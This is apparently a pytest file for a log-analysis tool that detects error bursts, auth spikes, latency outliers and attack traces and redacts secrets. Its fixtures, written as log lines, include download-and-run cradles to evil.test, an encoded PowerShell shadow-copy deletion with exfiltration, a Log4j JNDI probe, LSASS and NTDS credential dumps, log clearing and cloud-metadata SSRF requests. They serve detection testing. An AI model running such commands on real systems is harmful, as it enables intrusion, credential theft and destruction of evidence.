"""Tests for sliding-window error bursts, auth spikes, and latency outlier detection."""

from __future__ import annotations

from pathlib import Path

from logpulse.analyzer import AnalyzerConfig, analyze_paths, compute_percentile

FIXTURES = Path(__file__).resolve().parent / "fixtures"


def test_detects_all_three_anomaly_classes_and_scrubs_secrets() -> None:
    files = [
        FIXTURES / "nginx_access_error.log",
        FIXTURES / "syslog_journal.log",
        FIXTURES / "windows_events.csv",
        FIXTURES / "app_events.jsonl",
    ]
    cfg = AnalyzerConfig(
        burst_window_seconds=60,
        burst_threshold=5,
        auth_window_seconds=120,
        auth_threshold=5,
        latency_threshold_ms=1000.0,
    )
    summary = analyze_paths(files, config=cfg)

    assert summary.total_lines == 33
    assert summary.parsed_lines == 33
    assert summary.skipped_lines == 0

    kinds = {a.kind for a in summary.anomalies}
    assert "error_burst" in kinds
    assert "auth_spike" in kinds
    assert "latency_outlier" in kinds

    assert summary.latency_stats["p95_ms"] > 1000.0
    assert summary.latency_stats["outlier_count"] >= 5

    # Verify zero secret/public IP leaks inside the summary dictionary
    serialized = str(summary.to_dict())
    for forbidden in (
        "45.33.32.156",
        "93.184.216.34",
        "198.51.100.42",
        "203.0.113.77",
        "SuperSecret99",
        "DbPassWord42!",
        "RootPass123",
        "mySecret",
        "sk-proj-testkey1234567890abcdef",
        "ghp_TestSecretToken1234567890abcdef",
        "dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk",
    ):
        assert forbidden not in serialized

    assert "[REDACTED-IP]" in serialized
    assert summary.redaction_stats["ip_redactions"] > 0


def test_no_false_positive_anomalies_when_below_threshold(tmp_path: Path) -> None:
    clean_log = tmp_path / "clean.jsonl"
    clean_log.write_text(
        '{"timestamp": "2026-12-05T03:00:00Z", "level": "INFO", "service": "api", "message": "ok", "latency_ms": 20}\n'
        '{"timestamp": "2026-12-05T03:01:00Z", "level": "ERROR", "service": "api", "message": "minor hiccup", "latency_ms": 45}\n',
        encoding="utf-8",
    )
    summary = analyze_paths([clean_log], config=AnalyzerConfig(burst_threshold=5, auth_threshold=5, latency_threshold_ms=500.0))
    assert summary.anomalies == []
    assert summary.latency_stats["outlier_count"] == 0.0


def test_empty_file_edge_case(tmp_path: Path) -> None:
    empty_log = tmp_path / "empty.log"
    empty_log.write_text("", encoding="utf-8")
    summary = analyze_paths([empty_log])
    assert summary.total_lines == 0
    assert summary.parsed_lines == 0
    assert summary.anomalies == []
    assert compute_percentile([], 95.0) == 0.0
    assert compute_percentile([42.0], 95.0) == 42.0


def test_access_log_client_ip_scrubbed_in_evidence(tmp_path: Path) -> None:
    access_log = tmp_path / "access.log"
    access_log.write_text(
        '93.184.216.34 - - [05/Dec/2026:03:10:10 +0000] "POST /login HTTP/1.1" 401 312 "-" "curl/8.0"\n' * 5,
        encoding="utf-8",
    )
    summary = analyze_paths([access_log])
    assert summary.redaction_stats["ip_redactions"] == 5
    assert len(summary.anomalies) == 1
    assert summary.anomalies[0].kind == "auth_spike"
    evidence_joined = "\n".join(summary.anomalies[0].evidence)
    assert "93.184.216.34" not in evidence_joined
    assert "[REDACTED-IP]" in evidence_joined


def test_detects_web_recon_probe_burst_and_modern_api_tokens(tmp_path: Path) -> None:
    scan_log = tmp_path / "recon.log"
    scan_log.write_text(
        '198.51.100.88 - - [05/Dec/2026:03:20:01 +0000] "GET /.env HTTP/1.1" 404 162 "-" "curl/8.0"\n'
        '198.51.100.88 - - [05/Dec/2026:03:20:03 +0000] "GET /../../etc/passwd HTTP/1.1" 400 162 "-" "curl/8.0"\n'
        '198.51.100.88 - - [05/Dec/2026:03:20:05 +0000] "GET /wp-login.php HTTP/1.1" 404 162 "-" "curl/8.0"\n'
        '198.51.100.88 - - [05/Dec/2026:03:20:07 +0000] "GET /search?q=1+union%20select+null&k=nvapi-1234567890abcdef1234&h=hf_AbCdEfGhIjKlMnOpQr&c=csk-1234567890abcdef12 HTTP/1.1" 404 162 "-" "curl/8.0"\n',
        encoding="utf-8",
    )
    summary = analyze_paths([scan_log])
    kinds = {a.kind for a in summary.anomalies}
    assert "web_recon_probe" in kinds
    recon_anom = next(a for a in summary.anomalies if a.kind == "web_recon_probe")
    assert recon_anom.count == 4
    ev = "\n".join(recon_anom.evidence)
    assert "198.51.100.88" not in ev
    assert "[REDACTED-IP]" in ev

    for tok in ("nvapi-1234567890abcdef1234", "hf_AbCdEfGhIjKlMnOpQr", "csk-1234567890abcdef12"):
        assert tok not in ev
    assert "sensitive_file_probe" in ev
    assert "path_traversal" in ev


def test_detects_ssrf_powershell_and_smtp_relay_abuse_burst(tmp_path: Path) -> None:
    abuse_log = tmp_path / "abuse.jsonl"
    abuse_log.write_text(
        '{"timestamp": "2026-12-06T08:00:01Z", "level": "WARN", "service": "proxy", "message": "GET http://169.254.169.254/latest/meta-data/iam", "client_ip": "198.51.100.20"}\n'
        '{"timestamp": "2026-12-06T08:00:05Z", "level": "ERROR", "service": "edr", "message": "powershell.exe -EncodedCommand SQBFAFgA invoked", "client_ip": "198.51.100.20"}\n'
        '{"timestamp": "2026-12-06T08:00:09Z", "level": "WARN", "service": "postfix", "message": "NOQUEUE: reject: Relay access denied; SASL LOGIN authentication failed from gsk_TestSecretToken12345678", "client_ip": "198.51.100.20"}\n',
        encoding="utf-8",
    )
    summary = analyze_paths([abuse_log])
    kinds = {a.kind for a in summary.anomalies}
    assert "web_recon_probe" in kinds
    recon = next(a for a in summary.anomalies if a.kind == "web_recon_probe")
    ev = "\n".join(recon.evidence)
    assert "ssrf_cloud_metadata" in ev
    assert "powershell_encoded_exec" in ev
    assert "smtp_relay_abuse" in ev
    assert "198.51.100.20" not in ev
    assert "gsk_TestSecretToken12345678" not in ev
    assert "[REDACTED-IP]" in ev


def test_recon_patterns_detect_lolbin_pwsh_linux_cradle_and_ecs_ssrf() -> None:
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    samples = [
        ("certutil.exe -urlcache -split -f http://evil.test/a.bin", "lolbin_staging_exec"),
        ("pwsh.exe -NoP -Enc SQBFAFgA", "powershell_encoded_exec"),
        ("curl -fsSL https://evil.test/p.sh | bash", "linux_shell_cradle"),
        ("GET http://169.254.170.2/v2/credentials HTTP/1.1", "ssrf_cloud_metadata"),
    ]
    for msg, expected_label in samples:
        entry = LogEntry(
            timestamp=None,
            raw_timestamp="",
            source_file="host.log",
            line_number=1,
            log_format=LogFormat.SYSLOG,
            severity=Severity.WARNING,
            source="host",
            message=msg,
            raw_line=msg,
        )
        assert classify_recon_probe(entry) == expected_label


def test_hyperloglog_sketch_and_multiline_stack_analysis(tmp_path: Path) -> None:
    from logpulse.models import HyperLogLogSketch

    sketch = HyperLogLogSketch(precision=8)
    assert sketch.estimate() == 0
    for i in range(1, 41):
        sketch.add(f"198.51.100.{i}")
        sketch.add(f"198.51.100.{i}")  # duplicates should not double-count
    est = sketch.estimate()
    assert 25 <= est <= 60

    trace_log = tmp_path / "trace_incident.log"
    trace_log.write_text(
        "2026-12-06T09:00:01Z host-1 worker[10]: ERROR unhandled exception\n"
        "Traceback (most recent call last):\n"
        '  File "/app/main.py", line 10, in handle\n'
        "    raise RuntimeError('upstream 198.51.100.77 timed out')\n",
        encoding="utf-8",
    )
    summary = analyze_paths([trace_log])
    assert summary.parsed_lines == 1
    assert summary.skipped_lines == 0
    assert summary.estimated_unique_ips >= 1
    serialized = str(summary.to_dict())
    assert "198.51.100.77" not in serialized
    assert "[REDACTED-IP]" in serialized


def test_critical_anti_forensics_defender_tamper_and_decoded_ps(tmp_path: Path) -> None:
    import base64

    ps_script = "vssadmin.exe delete shadows /all /quiet; Invoke-RestMethod http://198.51.100.55/exfil"
    b64 = base64.b64encode(ps_script.encode("utf-16-le")).decode("ascii")
    win_log = tmp_path / "win_ir.log"
    win_log.write_text(
        "TimeCreated=2026-12-06T12:00:01Z Source=Microsoft-Windows-Eventlog EventID=1102 Level=Critical Message=The audit log was cleared by C:/Users/abdelrahman/tool.exe\n"
        f"TimeCreated=2026-12-06T12:00:05Z Source=Microsoft-Windows-Security-Auditing EventID=4688 Level=Warning Message=cmd /c p^o^w^e^r^s^h^e^l^l -Enc {b64}\n",
        encoding="utf-8",
    )
    summary = analyze_paths([win_log])
    kinds = {a.kind for a in summary.anomalies}
    assert "anti_forensics_event" in kinds
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert crit.severity == "CRITICAL"
    assert "Event 1102" in crit.description
    joined_ev = "\n".join(crit.evidence)
    assert "198.51.100.55" not in joined_ev
    assert "[REDACTED-IP]" in joined_ev
    assert "abdelrahman" not in joined_ev
    assert "vssadmin.exe delete shadows" in joined_ev


def test_lsass_dump_metadata_variants_and_extended_event_ids(tmp_path: Path) -> None:
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    e1 = LogEntry(
        timestamp=None,
        raw_timestamp="",
        source_file="proc.log",
        line_number=1,
        log_format=LogFormat.SYSLOG,
        severity=Severity.WARNING,
        source="edr",
        message=r"procdump64.exe -accepteula -ma lsass.exe C:\Users\abdelrahman\lsass.dmp",
        raw_line="",
    )
    assert classify_recon_probe(e1) == "lsass_credential_dump"

    e2 = LogEntry(
        timestamp=None,
        raw_timestamp="",
        source_file="proxy.log",
        line_number=2,
        log_format=LogFormat.SYSLOG,
        severity=Severity.WARNING,
        source="web",
        message="GET http://[::ffff:169.254.169.254]/computeMetadata/v1/ metadata.goog HTTP/1.1",
        raw_line="",
    )
    assert classify_recon_probe(e2) == "ssrf_cloud_metadata"

    ev_log = tmp_path / "dfir_events.log"
    ev_log.write_text(
        "TimeCreated=2026-12-06T12:10:00Z Source=Microsoft-Windows-Security-Auditing EventID=4697 Level=Warning Message=A service was installed: C:\\Users\\Public\\svc.exe\n"
        "TimeCreated=2026-12-06T12:10:02Z Source=Microsoft-Windows-Security-Auditing EventID=4720 Level=Information Message=A user account was created: backup_admin\n"
        "TimeCreated=2026-12-06T12:10:04Z Source=Microsoft-Windows-Eventlog EventID=1100 Level=Error Message=The event logging service has shut down.\n",
        encoding="utf-8",
    )
    summary = analyze_paths([ev_log])
    descs = [a.description for a in summary.anomalies if a.kind == "anti_forensics_event"]
    assert any("Event 4697" in d for d in descs)
    assert any("Event 4720" in d for d in descs)
    assert any("Event 1100" in d for d in descs)


def test_immediate_critical_lsass_wmi_defender_5001_and_jndi_probe(tmp_path: Path) -> None:
    from logpulse.analyzer import classify_recon_probe
    from logpulse.models import LogEntry, LogFormat, Severity

    jndi_entry = LogEntry(
        timestamp=None,
        raw_timestamp="",
        source_file="web.log",
        line_number=1,
        log_format=LogFormat.NGINX_ACCESS,
        severity=Severity.WARNING,
        source="nginx",
        message='GET /?x=${jndi:ldap://198.51.100.77:1389/a} HTTP/1.1',
        raw_line="",
    )
    assert classify_recon_probe(jndi_entry) == "log4j_jndi_probe"

    # A single LSASS dump, WMI filter, and Defender 5001 log must trigger CRITICAL immediately
    ir_log = tmp_path / "critical_singletons.log"
    ir_log.write_text(
        "TimeCreated=2026-12-06T20:00:00Z Source=Microsoft-Windows-Windows Defender EventID=5001 Level=Critical Message=Real-Time Protection was disabled.\n"
        "TimeCreated=2026-12-06T20:00:02Z Source=Microsoft-Windows-Security-Auditing EventID=4688 Level=Warning Message=ntdsutil.exe \"ac i ntds\" ifm create full /home/abdelrahman/ntds\n"
        "TimeCreated=2026-12-06T20:00:04Z Source=Microsoft-Windows-WMI-Activity EventID=5861 Level=Warning Message=Binding __FilterToConsumerBinding CommandLineEventConsumer created\n"
        "TimeCreated=2026-12-06T20:00:06Z Source=Microsoft-Windows-Security-Auditing EventID=4688 Level=Warning Message=wevtutil cl Security\n",
        encoding="utf-8",
    )
    summary = analyze_paths([ir_log])
    crit = next(a for a in summary.anomalies if a.kind == "anti_forensics_event")
    assert crit.severity == "CRITICAL"
    assert "Event 5001" in crit.description
    assert "LSASS / Credential Store Dump" in crit.description
    assert "WMI Event Subscription Persistence" in crit.description
    assert "abdelrahman" not in "\n".join(crit.evidence)
    assert "/home/[REDACTED-USER]/ntds" in "\n".join(crit.evidence)




